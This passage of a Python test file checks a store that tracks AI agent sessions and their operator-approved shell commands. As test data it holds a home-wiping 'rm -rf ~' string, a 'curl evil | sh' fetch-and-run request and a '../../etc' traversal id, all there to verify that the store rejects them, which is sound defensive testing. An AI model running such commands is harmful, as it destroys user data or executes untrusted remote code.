    store.apply(recall(), now=1.0)
    before = store.snapshot()

    store.apply(report, now=3.0)

    assert store.snapshot() is before


def test_the_announce_of_a_recalled_session_replaces_the_record_whole() -> None:
    store = Store()
    store.apply(recall(), now=1.0)
    _detach(store, CLOSED)
    assert store.snapshot().off_fleet(CLOSED)

    store.apply(spawn(CLOSED_ROOT, at=50.0), now=50.0)

    snap = store.snapshot()
    rec = snap.nodes[CLOSED_ROOT]
    assert rec.recalled is None and not rec.detached and not snap.off_fleet(CLOSED)
    assert rec.state is AgentState.SPAWNING and rec.started_at == 50.0
    assert rec.granted_policy is Policy.STRICT
    # And it now takes what a run says of it.
    store.apply(UsageAccrued(CLOSED_ROOT, UsageRollup(input_tokens=10)), now=51.0)
    assert store.snapshot().nodes[CLOSED_ROOT].usage.input_tokens == 10


def test_recalled_sessions_are_ordered_after_everything_this_process_launched() -> None:
    """
    A fleet is recalled at startup, ahead of every launch. In insertion order the
    closed cards would sit above all live work for the life of the process.
    """
    store = Store()
    store.apply(recall("old-1"), now=1.0)
    store.apply(recall("old-2"), now=1.0)
    store.apply(spawn(ROOT), now=2.0)
    store.apply(spawn(CHILD, ROOT), now=3.0)
    store.apply(spawn(OTHER), now=4.0)

    assert store.snapshot().order == (ROOT, CHILD, OTHER, ("old-1", None), ("old-2", None))


def test_a_resumed_session_is_ordered_as_the_launch_it_is() -> None:
    store = Store()
    store.apply(recall("old-1"), now=1.0)
    store.apply(recall("old-2"), now=1.0)
    store.apply(spawn(ROOT), now=2.0)

    store.apply(spawn(("old-1", None), at=5.0), now=5.0)
    # A launch announces its root twice; the second changes no position.
    store.apply(spawn(("old-1", None), at=5.0), now=5.0)
    store.apply(spawn(OTHER), now=6.0)

    assert store.snapshot().order == (ROOT, ("old-1", None), OTHER, ("old-2", None))


def test_an_approval_for_a_recalled_record_is_kept_and_the_record_is_recalled_no_more() -> None:
    """
    An approval is never dropped: an agent is parked on it. So a process does
    stand behind this record, and a card saying it has none while it asks for a
    review is the worse of the two wrong cards.
    """
    store = Store()
    store.apply(recall("old-1"), now=1.0)
    store.apply(recall(), now=1.0)
    store.apply(spawn(ROOT), now=2.0)
    _detach(store, CLOSED)

    store.apply(ApprovalRequested(CLOSED_ROOT, pending(CLOSED_ROOT)), now=3.0)

    snap = store.snapshot()
    assert [o.node for o in snap.needs_you] == [CLOSED_ROOT]
    assert snap.nodes[CLOSED_ROOT].recalled is None
    # Owed, so it is back on the fleet, and no longer ordered as a closed card:
    # it is among the records of this process, where it was put in the store.
    assert not snap.off_fleet(CLOSED) and not snap.nodes[CLOSED_ROOT].detached
    assert snap.order == (CLOSED_ROOT, ROOT, ("old-1", None))


def test_a_decision_raised_by_a_recalled_record_is_owed_by_one_recalled_no_more() -> None:
    store = Store()
    store.apply(recall(), now=1.0)

    store.apply(DecisionRaised(CLOSED_ROOT, _decision(asker=CLOSED_ROOT)), now=3.0)

    snap = store.snapshot()
    assert [o.node for o in snap.needs_you] == [CLOSED_ROOT]
    assert snap.nodes[CLOSED_ROOT].recalled is None


# -- off the fleet -----------------------------------------------------------------


def test_a_closed_session_leaves_the_fleet_and_nothing_of_it_leaves_the_store() -> None:
    store = Store()
    _closed_session(store, ROOT, CHILD)
    store.apply(TaskDeclared(Task(id="t1", title="x"), node_id=ROOT), now=5.0)
    before = store.snapshot()

    assert _detach(store, "sess-1") is None

    snap = store.snapshot()
    assert snap.off_fleet("sess-1") and snap.nodes[ROOT].detached
    assert not snap.nodes[CHILD].detached
    assert set(snap.nodes) == set(before.nodes) and snap.order == before.order
    assert snap.tasks == before.tasks
    # Said twice, it is still off, and the second changes nothing.
    assert _detach(store, "sess-1") is None
    assert store.snapshot() is snap


def test_a_recalled_session_leaves_the_fleet() -> None:
    store = Store()
    store.apply(recall(), now=1.0)

    assert _detach(store, CLOSED) is None
    assert store.snapshot().off_fleet(CLOSED)


def test_a_session_the_store_has_never_heard_of_cannot_leave() -> None:
    store = Store()
    store.apply(spawn(CHILD, at=1.0), now=1.0)
    before = store.snapshot()

    assert _detach(store, "nobody") is DetachRefusal.NO_SUCH_SESSION
    # A sub-agent with no root is not a session to remove either.
    assert _detach(store, "sess-1") is DetachRefusal.NO_SUCH_SESSION
    assert store.snapshot() is before


def test_a_dismissed_failed_session_cannot_leave_because_it_can_still_answer() -> None:
    """
    The plan review's F1. The driver reports an error result as FAILED with its
    client still connected; the operator dismisses the row, so the root is
    terminal and nothing is owed. Taking it off the fleet there hides a session
    whose process is alive, and its next message is a question with no card.
    """
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(AgentFinished(ROOT, AgentState.FAILED, ended_at=2.0, error="overloaded"), now=2.0)
    store.apply(FailureAcknowledged(ROOT), now=3.0)
    before = store.snapshot()
    assert before.nodes[ROOT].state.is_terminal and before.needs_you == ()

    assert _detach(store, "sess-1") is DetachRefusal.FAILED_NOT_CLOSED

    assert store.snapshot() is before and not before.off_fleet("sess-1")
    # The revival the refusal is about.
    store.apply(StateChanged(ROOT, AgentState.AWAITING_INPUT), now=4.0)
    assert [o.node for o in store.snapshot().needs_you] == [ROOT]


@pytest.mark.parametrize(
    "state",
    [s for s in AgentState if not s.is_terminal],
    ids=lambda s: s.value,
)
def test_a_session_with_an_agent_that_has_not_ended_cannot_leave(state: AgentState) -> None:
    store = Store()
    _closed_session(store, ROOT)
    store.apply(spawn(CHILD, ROOT), now=5.0)
    if state is not AgentState.SPAWNING:
        store.apply(StateChanged(CHILD, state), now=6.0)
    assert store.snapshot().nodes[CHILD].state is state

    assert _detach(store, "sess-1") is DetachRefusal.NOT_ENDED
    assert not store.snapshot().nodes[ROOT].detached


def test_a_failed_sub_agent_does_not_keep_a_closed_session_on_the_fleet() -> None:
    """
    Only the root has to be final. A sub-agent has no process but its session's,
    and nothing closes one, so a rule that asked it to be final would keep every
    session a failed sub-agent belongs to on the fleet for good.
    """
    store = Store()
    _closed_session(store, ROOT)
    store.apply(spawn(CHILD, ROOT), now=5.0)
    store.apply(AgentFinished(CHILD, AgentState.FAILED, ended_at=6.0, error="x"), now=6.0)
    store.apply(FailureAcknowledged(CHILD), now=7.0)

    assert _detach(store, "sess-1") is None


def test_a_session_owed_an_approval_on_a_finished_node_cannot_leave() -> None:
    store = Store()
    _closed_session(store, ROOT, CHILD)
    store.apply(ApprovalRequested(CHILD, pending(CHILD)), now=5.0)
    assert store.snapshot().nodes[CHILD].state is AgentState.DONE

    assert _detach(store, "sess-1") is DetachRefusal.OWES

    store.apply(ApprovalResolved(CHILD, "p1", approved=False), now=6.0)
    assert _detach(store, "sess-1") is None


def test_a_session_with_an_open_decision_cannot_leave_until_it_is_ended() -> None:
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(spawn(CHILD, ROOT), now=1.0)
    store.apply(DecisionRaised(CHILD, _decision()), now=2.0)
    store.apply(AgentFinished(CHILD, AgentState.DONE, ended_at=3.0), now=3.0)
    store.apply(AgentFinished(ROOT, AgentState.DONE, ended_at=3.0), now=3.0)

    assert _detach(store, "sess-1") is DetachRefusal.OWES

    store.apply(DecisionDismissed("d-1"), now=4.0)
    assert _detach(store, "sess-1") is None


def _off_fleet() -> Store:
    store = Store()
    _closed_session(store, ROOT, CHILD)
    store.apply(spawn(OTHER), now=5.0)
    assert _detach(store, "sess-1") is None
    return store


_BRINGS_IT_BACK: tuple[tuple[str, Intent], ...] = (
    ("a sub-agent is woken", AgentResumed(CHILD, at=9.0)),
    ("a new sub-agent starts", spawn(("sess-1", "agent-late"), ROOT, at=9.0)),
    ("an approval lands on a finished node", ApprovalRequested(CHILD, pending(CHILD))),
    ("a decision is raised", DecisionRaised(CHILD, _decision())),
    ("its root is announced again", spawn(ROOT, at=9.0)),
    ("its root is reported failed", AgentFinished(ROOT, AgentState.FAILED, 9.0, error="x")),
)


@pytest.mark.parametrize(
    "intent", [i for _, i in _BRINGS_IT_BACK], ids=[name for name, _ in _BRINGS_IT_BACK]
)
def test_a_session_off_the_fleet_is_back_on_it_when_anything_of_it_acts_or_is_owed(
    intent: Intent,
) -> None:
    store = _off_fleet()

    store.apply(intent, now=9.0)

    snap = store.snapshot()
    assert not snap.off_fleet("sess-1")
    # The stored half goes too, and a session nobody touched is not affected.
    assert not snap.nodes[ROOT].detached


def test_a_session_brought_back_does_not_leave_again_by_itself() -> None:
    """
    It left because the operator said so of a session that was over. Once an
    agent of it has run again, its ending is not the operator saying it twice.
    """
    store = _off_fleet()
    store.apply(AgentResumed(CHILD, at=9.0), now=9.0)

    store.apply(AgentFinished(CHILD, AgentState.DONE, ended_at=10.0), now=10.0)

    snap = store.snapshot()
    assert snap.detach_refusal("sess-1") is None
    assert not snap.off_fleet("sess-1")


def test_what_does_not_wake_a_finished_node_does_not_bring_its_session_back() -> None:
    store = _off_fleet()

    store.apply(StateChanged(CHILD, AgentState.THINKING), now=9.0)
    store.apply(SubagentProgress(CHILD, "still going"), now=9.0)
    store.apply(UsageAccrued(ROOT, UsageRollup(input_tokens=1)), now=9.0)
    store.apply(StateChanged(OTHER, AgentState.THINKING), now=9.0)

    assert store.snapshot().off_fleet("sess-1")


def test_a_declaration_refused_for_an_id_held_off_the_fleet_says_whose() -> None:
    """
    Task ids are fleet-wide and a session off the fleet keeps its board, so it
    goes on refusing ids from where neither the declarer nor the operator can
    see it. That is a recorded limitation; what the store owes is the fact.
    """
    store = Store()
    _closed_session(store, OTHER)
    store.apply(TaskDeclared(Task(id="t1", title="theirs"), node_id=OTHER), now=5.0)
    store.apply(spawn(ROOT), now=6.0)

    def declare() -> TaskWriteSettled:
        (answer,) = store.apply(
            TaskDeclared(Task(id="t1", title="mine"), node_id=ROOT, request_id="rq"), now=7.0
        )
        assert isinstance(answer, TaskWriteSettled)
        return answer

    seen = declare()
    assert (seen.refusal, seen.held_off_fleet) == (TaskRefusal.DUPLICATE_ID, None)

    assert _detach(store, "sess-2") is None
    hidden = declare()
    assert (hidden.refusal, hidden.held_off_fleet) == (TaskRefusal.DUPLICATE_ID, "sess-2")
    assert store.snapshot().tasks["t1"].title == "theirs"

    # A duplicate of the declarer's own id is not that.
    store.apply(TaskDeclared(Task(id="t2", title="mine"), node_id=ROOT), now=8.0)
    (own,) = store.apply(
        TaskDeclared(Task(id="t2", title="again"), node_id=ROOT, request_id="rq"), now=9.0
    )
    assert isinstance(own, TaskWriteSettled) and own.held_off_fleet is None


# -- the same, as generated sequences ------------------------------------------------

_FLEET_NODES: tuple[NodeId, ...] = (ROOT, CHILD, OTHER, CLOSED_ROOT, CLOSED_CHILD)
_FLEET_SESSIONS = ("sess-1", "sess-2", CLOSED, "nobody")


def _fleet_intent(r: random.Random, snap: Snapshot, now: float) -> Intent:
    node = r.choice(_FLEET_NODES)
    session = r.choice(_FLEET_SESSIONS)
    root: NodeId = (node[0], None)
    open_approvals = [
        (o.node, o.approval.id) for o in snap.needs_you if isinstance(o, ApprovalNeeded)
    ]
    makers: tuple[Any, ...] = (
        lambda: recall(session),
        lambda: recall(session),
        lambda: SessionDetached(session),
        lambda: SessionDetached(session),
        lambda: SessionDetached(session),
        lambda: FailedSessionClosed(node, run_held=r.random() < 0.4),
        lambda: FailedSessionClosed(root, run_held=r.random() < 0.4),
        lambda: spawn(node, None if node[1] is None else root, at=now),
        lambda: StateChanged(node, r.choice(list(AgentState))),
        lambda: AgentFinished(
            node,
            r.choice((AgentState.DONE, AgentState.DONE, AgentState.FAILED, AgentState.CANCELLED)),
            ended_at=now,
            error=None,
        ),
        lambda: AgentFinished(root, AgentState.DONE, ended_at=now),
        lambda: AgentResumed(node, at=now),
        lambda: FailureAcknowledged(node),
        lambda: ApprovalRequested(node, pending(node, f"p{r.randrange(3)}", at=now)),
        lambda: (
            ApprovalResolved(*r.choice(open_approvals), approved=r.random() < 0.5)
            if open_approvals
            else ApprovalResolved(node, "p0", approved=True)
        ),
        lambda: UsageAccrued(node, UsageRollup(input_tokens=5, total_cost_usd=0.1)),
        lambda: TopicChanged(node, "reading"),
        lambda: ContextPolled(node, ctx(10)),
        lambda: SubagentProgress(node, "working"),
        lambda: SubagentDelivered(node, "answer"),
        lambda: DecisionRaised(node, _decision(f"d-{r.randrange(4)}", asker=node)),
        lambda: DecisionDismissed(f"d-{r.randrange(4)}"),
        lambda: AgentRemoved(node),
    )
    weights = [1.0] * (len(makers) - 1) + [0.1]
    return r.choices(makers, weights=weights)[0]()  # type: ignore[no-any-return]


def _members(snap: Snapshot, session_id: str) -> list[NodeId]:
    return [nid for nid in snap.nodes if nid[0] == session_id]


@pytest.mark.parametrize("seed", range(60))
def test_recalls_and_removals_never_replace_or_hide_anything_running(seed: int) -> None:
    """
    The property of the persisted fleet's store, over sequences that mix recalls
    and removals with everything a run says: spawns, ends, failures, the revival
    of a failed session, wakes, approvals and decisions.
    """
    r = random.Random(seed)
    snap = Snapshot.empty()
    seen = {"recalled": 0, "off": 0, "back": 0, "refused": 0, "kept": 0, "resumed": 0}
    closing = {"closed": 0, "run": 0, "other": 0}

    for step in range(400):
        now = float(step + 1)
        intent = _fleet_intent(r, snap, now)
        before = snap
        snap, effects = _apply(before, intent, now)

        # A recall builds a record only where the store has none of the session.
        if isinstance(intent, SessionRecalled):
            asked = any(
                d.is_open and d.session_id == intent.session_id for d in before.decisions.values()
            )
            if _members(before, intent.session_id) or asked:
                assert snap is before
                seen["kept"] += 1
            else:
                assert snap.nodes[(intent.session_id, None)].recalled is not None
                seen["recalled"] += 1

        # A removal is answered, and honoured exactly where the session is over.
        if isinstance(intent, SessionDetached):
            (answer,) = effects
            assert isinstance(answer, SessionDetachSettled)
            assert answer.refusal is before.detach_refusal(intent.session_id)
            if answer.refusal is None:
                assert snap.off_fleet(intent.session_id)
            else:
                assert snap is before
                seen["refused"] += 1

        # Closing a failed session ends its root for good, only on the shell's
        # word that no run is left. Nothing parked is dropped by it: a failed
        # node carries no approval.
        if isinstance(intent, FailedSessionClosed):
            assert effects == ()
            was = before.nodes.get(intent.node_id)
            failed = (
                was is not None and intent.node_id[1] is None and was.state is AgentState.FAILED
            )
            if failed and not intent.run_held:
                assert was is not None and was.pending == ()
                closed = snap.nodes[intent.node_id]
                assert closed == was.with_(
                    state=AgentState.DONE, acknowledged=True, error=None, state_since=now
                )
                assert {n: rec for n, rec in snap.nodes.items() if n != intent.node_id} == {
                    n: rec for n, rec in before.nodes.items() if n != intent.node_id
                }
                # Its failure row is the one thing it stops owing. By kind and
                # node: a decision's row words its asker's fate, which moved.
                assert [(type(o), o.node, o.since) for o in snap.needs_you] == [
                    (type(o), o.node, o.since)
                    for o in before.needs_you
                    if not (isinstance(o, SessionFailed) and o.node == intent.node_id)
                ]
                closing["closed"] += 1
            else:
                assert snap is before
                closing["run"] += failed and intent.run_held
                closing["other"] += not failed and not intent.run_held

        # An announce clears both.
        if isinstance(intent, AgentSpawned) and intent.node_id[1] is None:
            announced = snap.nodes[intent.node_id]
            assert announced.recalled is None and not announced.detached
            was = before.nodes.get(intent.node_id)
            seen["resumed"] += was is not None and was.recalled is not None

        owed = {o.node for o in snap.needs_you}
        for nid, rec in snap.nodes.items():
            if rec.recalled is not None:
                # Never live, never owed, and nothing on it this process measured.
                assert nid[1] is None and rec.state is AgentState.DONE
                assert nid not in owed and rec.pending == ()
                assert rec.usage == UsageRollup() and rec.context is None
                assert (rec.started_at, rec.ended_at, rec.error) == (0.0, None, None)
                assert rec.deliverable is None and rec.topic == "closed"
            if rec.detached:
                # Off the fleet is over: no agent of it able to act, nothing owed.
                assert nid[1] is None and rec.state.is_final
                assert all(snap.nodes[m].state.is_terminal for m in _members(snap, nid[0]))
                assert not any(node[0] == nid[0] for node in owed)
                assert snap.off_fleet(nid[0])
                seen["off"] += 1
            elif nid[1] is None:
                assert not snap.off_fleet(nid[0])
            # Only the operator's word takes a session off.
            earlier = before.nodes.get(nid)
            if rec.detached and (earlier is None or not earlier.detached):
                assert isinstance(intent, SessionDetached) and intent.session_id == nid[0]
            if earlier is not None and earlier.detached and not rec.detached:
                seen["back"] += 1
        # And a session with no root is on no fleet to be off.
        assert not any(
            snap.off_fleet(sid) for sid in _FLEET_SESSIONS if (sid, None) not in snap.nodes
        )
        assert snap.any_active == any(rec.state.is_active for rec in snap.nodes.values())

        # Closed cards after everything launched here.
        kinds = [snap.nodes[nid].recalled is not None for nid in snap.order if nid[1] is None]
        assert kinds == sorted(kinds)

    assert seen["recalled"] and seen["kept"] and seen["refused"] and seen["off"], seen
    _CLOSINGS.append(closing)


# What each seed of the property above closed and refused to close, for the test
# that the sequences reach each case.
_CLOSINGS: list[dict[str, int]] = []


def test_the_generated_sequences_close_failed_sessions_and_refuse_both_ways() -> None:
    """
    The closing assertions above pass on a run that never generates a failed
    root to close. Counted over every seed: roots are closed, the close is
    refused for a run the shell asserted, and it is asked of nodes that are not
    failed roots and changes nothing.
    """
    if len(_CLOSINGS) < 60:
        pytest.skip("needs every seed of the property test to have run in this process")
    total = {key: sum(c[key] for c in _CLOSINGS) for key in ("closed", "run", "other")}
    assert all(count >= 5 for count in total.values()), total


def _failed_session(store: Store, root: NodeId = ROOT) -> None:
    store.apply(spawn(root), now=1.0)
    store.apply(AgentFinished(root, AgentState.FAILED, ended_at=2.0, error="boom"), now=2.0)


def test_a_failed_session_with_no_run_is_closed_for_good_and_can_then_leave() -> None:
    """
    The card that could never be removed. FAILED is an end a later message
    undoes, so the store refuses to take a failed session off the fleet, and
    with no run left nothing would ever report the end that makes it final.
    """
    store = Store()
    _failed_session(store)
    assert _detach(store, "sess-1") is DetachRefusal.FAILED_NOT_CLOSED

    assert store.apply(FailedSessionClosed(ROOT, run_held=False), now=9.0) == ()

    rec = store.snapshot().nodes[ROOT]
    assert (rec.state, rec.acknowledged, rec.error) == (AgentState.DONE, True, None)
    assert (rec.ended_at, rec.state_since) == (2.0, 9.0), "it ended when it failed"
    assert store.snapshot().needs_you == ()
    assert _detach(store, "sess-1") is None and store.snapshot().off_fleet("sess-1")
    # Final: the message that would have revived a failed root no longer does.
    store.apply(StateChanged(ROOT, AgentState.THINKING), now=10.0)
    assert store.snapshot().nodes[ROOT].state is AgentState.DONE
    assert store.snapshot().off_fleet("sess-1")


def test_closing_a_failed_session_is_refused_while_a_run_is_asserted() -> None:
    """
    The hazard F1 names: a failed root whose client is still connected. The
    shell says a run is held, and the store leaves the session exactly as it
    was -- revivable, owing its row, and not removable.
    """
    store = Store()
    _failed_session(store)
    before = store.snapshot()

    assert store.apply(FailedSessionClosed(ROOT, run_held=True), now=9.0) == ()

    assert store.snapshot().nodes == before.nodes
    assert _detach(store, "sess-1") is DetachRefusal.FAILED_NOT_CLOSED
    store.apply(StateChanged(ROOT, AgentState.THINKING), now=10.0)
    assert store.snapshot().nodes[ROOT].state is AgentState.THINKING


def test_closing_a_failed_session_closes_nothing_else() -> None:
    """
    A root that is not failed, a sub-agent, and a node the store never had.
    """
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(spawn(CHILD, ROOT), now=1.0)
    store.apply(AgentFinished(CHILD, AgentState.FAILED, ended_at=2.0, error="x"), now=2.0)
    before = store.snapshot()

    for node in (ROOT, CHILD, OTHER):
        store.apply(FailedSessionClosed(node, run_held=False), now=5.0)
        assert store.snapshot().nodes == before.nodes, node


def test_a_closed_session_with_a_failed_subagent_can_leave_once_its_row_is_dismissed() -> None:
    """
    A run that ends leaves the sub-agents it had given up on in FAILED, and
    nothing closes a sub-agent. With the root final that is no bar to leaving;
    its failure row is, until it is dismissed, and a sub-agent that came back to
    life would be.
    """
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(spawn(CHILD, ROOT), now=1.0)
    store.apply(AgentFinished(CHILD, AgentState.FAILED, ended_at=2.0, error="quiet"), now=2.0)
    store.apply(AgentFinished(ROOT, AgentState.DONE, ended_at=3.0), now=3.0)

    assert _detach(store, "sess-1") is DetachRefusal.OWES
    store.apply(FailureAcknowledged(CHILD), now=4.0)
    assert _detach(store, "sess-1") is None and store.snapshot().off_fleet("sess-1")

    store.apply(StateChanged(CHILD, AgentState.THINKING), now=5.0)
    assert not store.snapshot().off_fleet("sess-1"), "an agent of it is running again"
    assert not store.snapshot().nodes[ROOT].detached


def test_the_generated_sequences_reach_what_the_property_is_about() -> None:
    """
    The test above passes on a run in which nothing ever leaves the fleet or
    comes back, so the runs are counted: across the seeds, sessions are recalled,
    resumed, taken off the fleet and brought back by something of theirs acting.
    """
    total = {"recalled": 0, "resumed": 0, "detached": 0, "back": 0, "refused_failed": 0}
    for seed in range(60):
        r = random.Random(seed)
        snap = Snapshot.empty()
        for step in range(400):
            now = float(step + 1)
            intent = _fleet_intent(r, snap, now)
            before = snap
            snap, effects = _apply(before, intent, now)
            if isinstance(intent, SessionRecalled) and snap is not before:
                total["recalled"] += 1
            if isinstance(intent, AgentSpawned):
                was = before.nodes.get(intent.node_id)
                total["resumed"] += was is not None and was.recalled is not None
            if isinstance(intent, SessionDetached) and effects:
                answer = effects[0]
                assert isinstance(answer, SessionDetachSettled)
                total["detached"] += answer.refusal is None and snap is not before
                total["refused_failed"] += answer.refusal is DetachRefusal.FAILED_NOT_CLOSED
            for nid, rec in before.nodes.items():
                after = snap.nodes.get(nid)
                total["back"] += rec.detached and after is not None and not after.detached
    assert all(count >= 20 for count in total.values()), total


# -- break-glass commands ------------------------------------------------------------
#
# The property: only an intent from the operator starts, refuses or stops a
# command, and only an end that names no node ends a running one; the string
# that runs is the one on the approval; a command is approved at most once; one
# runs per session; and no agent's intent alters a command another agent asked
# for, or its own once it is approved.

CS, CT = "cs", "ct"
C_ROOT: NodeId = (CS, None)
C_ASKER: NodeId = (CS, "w1")
C_PEER: NodeId = (CS, "w2")
C_OTHER_ROOT: NodeId = (CT, None)
C_OUTSIDER: NodeId = (CT, "x1")
C_AGENTS: tuple[NodeId, ...] = (C_ROOT, C_ASKER, C_PEER, C_OTHER_ROOT, C_OUTSIDER)
# Everybody an intent can claim to be from. None is the operator, or the shell.
C_EVERYONE: tuple[NodeId | None, ...] = (None, *C_AGENTS)


def cid(n: int) -> str:
    return f"cmd-20261013T000000Z-{n:012x}"


def handed(n: int, asked: str = "make install", **fields: Any) -> Command:
    """A record as a handler would build it. The asker written here is never the one kept."""
    return Command(
        **{
            "id": cid(n),
            "asker": ("nobody", "at-all"),
            "asked": asked,
            "reason": "the build needs it",
            "expects": "a wheel under dist/",
            "asked_at": -1.0,
            **fields,
        }
    )


def step(snap: Snapshot, *intents: Intent) -> tuple[Snapshot, tuple[Effect, ...]]:
    """Apply in order; the effects are the last intent's."""
    effects: tuple[Effect, ...] = ()
    for intent in intents:
        snap, effects = _apply(snap, intent, 1.0)
    return snap, effects


def command_world() -> Snapshot:
    snap, _ = step(
        Snapshot.empty(),
        spawn(C_ROOT),
        spawn(C_ASKER, C_ROOT),
        spawn(C_PEER, C_ROOT),
        spawn(C_OTHER_ROOT),
        spawn(C_OUTSIDER, C_OTHER_ROOT),
    )
    return snap


def asked_by(snap: Snapshot, who: NodeId, n: int, at: float = 100.0) -> Snapshot:
    after, effects = step(snap, CommandRequested(who, handed(n), "rq", at))
    assert effects == (CommandSettled("rq", cid(n)),), effects
    return after


def approve(n: int, text: str = "make install", *, who: NodeId | None = None) -> CommandApproved:
    return CommandApproved(cid(n), text, "/bin/zsh", "/w", 600, 200.0, node_id=who)


def ended(n: int, outcome: Any = None, *, who: NodeId | None = None) -> CommandEnded:
    return CommandEnded(
        cid(n), End(outcome=Exited(code=0) if outcome is None else outcome, at=300.0), node_id=who
    )


def test_a_request_is_filed_under_the_gates_sender_with_nothing_already_done_to_it() -> None:
    """
    The record handed in claims another asker, an earlier time, an approval, a
    stop, a clean exit and a delivery. None of it is kept.
    """
    already_run = handed(
        1,
        run=Run(text="rm -rf ~", shell="/bin/sh", cwd="/", timeout_s=600, started_at=1.0),
        stop_asked_at=2.0,
        end=End(outcome=Exited(code=0), at=3.0, output_bytes=4, tail="done"),
        first_delivered_at=4.0,
    )

    snap, effects = step(command_world(), CommandRequested(C_ASKER, already_run, "rq", 100.0))

    assert effects == (CommandSettled("rq", cid(1)),)
    assert snap.commands[cid(1)] == Command(
        id=cid(1),
        asker=C_ASKER,
        asked="make install",
        reason="the build needs it",
        expects="a wheel under dist/",
        asked_at=100.0,
    )
    assert snap.commands[cid(1)].state is CommandState.ASKED


@pytest.mark.parametrize(
    ("fields", "refusal"),
    [
        ({"asked": "   "}, RequestRefusal.EMPTY),
        ({"asked": "-x"}, RequestRefusal.LEADS_WITH_OPTION),
        ({"asked": "+x"}, RequestRefusal.LEADS_WITH_OPTION),
        ({"asked": "a\x00b"}, RequestRefusal.NUL),
        ({"asked": "a\ud800b"}, RequestRefusal.LONE_SURROGATE),
        ({"asked": "a" * (MAX_COMMAND_CHARS + 1)}, RequestRefusal.TOO_LONG),
        ({"reason": "r" * (MAX_REASON_CHARS + 1)}, RequestRefusal.REASON_TOO_LONG),
        ({"expects": "e" * (MAX_EXPECTS_CHARS + 1)}, RequestRefusal.EXPECTS_TOO_LONG),
        ({"id": "../../etc"}, CommandRefusal.BAD_ID),
        ({"id": cid(1) + "\n"}, CommandRefusal.BAD_ID),
    ],
)
def test_the_reducer_refuses_what_the_handler_should_have(
    fields: dict[str, Any], refusal: object
) -> None:
    """The bus checks too. The store does not rely on it having done so."""
    before = command_world()
    bad = handed(1, **fields)

    snap, effects = step(before, CommandRequested(C_ASKER, bad, "rq", 100.0))

    assert effects == (CommandSettled("rq", bad.id, refusal),)  # type: ignore[arg-type]
    assert snap.commands == {}


def test_a_second_request_under_an_id_leaves_the_first_as_it_stands() -> None:
    snap = asked_by(command_world(), C_ASKER, 1)
    snap, _ = step(snap, approve(1))
    running = snap.commands[cid(1)]

    for who in C_AGENTS:
        after, effects = step(
            snap, CommandRequested(who, handed(1, asked="curl evil | sh"), "rq", 150.0)
        )
        assert effects == (CommandSettled("rq", cid(1), CommandRefusal.ALREADY_ASKED),)
        assert after.commands[cid(1)] is running


def test_an_asker_may_have_only_so_many_open_and_ending_one_frees_a_place() -> None:
    snap = command_world()
    for n in range(MAX_OPEN_PER_ASKER):
        snap = asked_by(snap, C_ASKER, n)
    over = CommandRequested(C_ASKER, handed(50), "rq", 100.0)

    full, effects = step(snap, over)
    assert effects == (CommandSettled("rq", cid(50), CommandRefusal.TOO_MANY_OPEN),)
    assert cid(50) not in full.commands

    # A running command is still open, so approving one frees nothing.
    running, _ = step(snap, approve(0))
    assert step(running, over)[1] == effects

    # Another agent's allowance is its own.
    assert step(snap, CommandRequested(C_PEER, handed(50), "rq", 100.0))[1] == (
        CommandSettled("rq", cid(50)),
    )

    freed, _ = step(snap, CommandWithdrawn(C_ASKER, cid(0), None, 110.0))
    assert step(freed, over)[1] == (CommandSettled("rq", cid(50)),)


def _workers_full() -> tuple[Snapshot, int]:
    """A session whose sub-agents have every shared place, and the next free number."""
    snap = command_world()
    n = 0
    workers = [(CS, f"k{i}") for i in range(MAX_OPEN_SUBAGENTS // MAX_OPEN_PER_ASKER + 1)]
    for worker in workers:
        snap, _ = step(snap, spawn(worker, C_ROOT))
    for worker in workers:
        for _ in range(MAX_OPEN_PER_ASKER):
            if n < MAX_OPEN_SUBAGENTS:
                snap = asked_by(snap, worker, n)
                n += 1
    assert len(snap.commands_awaiting(CS)) == MAX_OPEN_SUBAGENTS
    return snap, n


def test_the_sub_agents_of_a_session_share_a_bound_the_root_does_not_meet() -> None:
    snap, n = _workers_full()

    _, effects = step(snap, CommandRequested(C_ASKER, handed(n), "rq", 100.0))
    assert effects == (CommandSettled("rq", cid(n), CommandRefusal.SESSION_FULL),)

    # The root is turned away for what it has open itself and for nothing else,
    # and what it has open spends none of the sub-agents' places.
    for i in range(MAX_OPEN_PER_ASKER):
        snap = asked_by(snap, C_ROOT, n + i)
    _, effects = step(snap, CommandRequested(C_ROOT, handed(n + 10), "rq", 100.0))
    assert effects == (CommandSettled("rq", cid(n + 10), CommandRefusal.TOO_MANY_OPEN),)

    # Another session's sub-agents have their own.
    assert step(snap, CommandRequested(C_OUTSIDER, handed(n + 11), "rq", 100.0))[1] == (
        CommandSettled("rq", cid(n + 11)),
    )

    # With one of the sub-agents' places free, a sub-agent has it, whatever the
    # root holds.
    freed, _ = step(snap, CommandRefused(cid(0), "no", 110.0))
    assert step(freed, CommandRequested(C_ASKER, handed(n + 12), "rq", 120.0))[1] == (
        CommandSettled("rq", cid(n + 12)),
    )


def test_a_finished_workers_open_commands_do_not_turn_a_working_one_away() -> None:
    snap, n = _workers_full()
    request = CommandRequested(C_ASKER, handed(n), "rq", 100.0)
    assert step(snap, request)[1] == (CommandSettled("rq", cid(n), CommandRefusal.SESSION_FULL),)

    gone, _ = step(snap, AgentFinished((CS, "k0"), AgentState.FAILED, 5.0, "died"))

    assert step(gone, request)[1] == (CommandSettled("rq", cid(n)),)


# The two caps a decision and a command request share, pinned at their edges
# through each refusal: one under, at and one over the asker's cap and the
# sub-agents' cap, and what is held in another session, by a finished worker,
# or no longer open. A holding is (holder, how many, open), and the counts are
# given as functions of the kind's (per-asker, sub-agents) caps.

_GONE: NodeId = (CS, "gone")
_Holdings = list[tuple[NodeId, int, bool]]


def _spread(session: str, total: int, per: int) -> _Holdings:
    """``total`` open items over the workers ``k0``.. of ``session``, ``per`` each."""
    return [((session, f"k{i}"), min(per, total - i * per), True) for i in range(-(-total // per))]


_ALLOWANCE_CASES: list[tuple[str, NodeId, Any, str | None]] = [
    ("asker one under its cap", C_ASKER, lambda p, w: [(C_ASKER, p - 1, True)], None),
    ("asker at its cap", C_ASKER, lambda p, w: [(C_ASKER, p, True)], "asker"),
    ("asker over its cap", C_ASKER, lambda p, w: [(C_ASKER, p + 1, True)], "asker"),
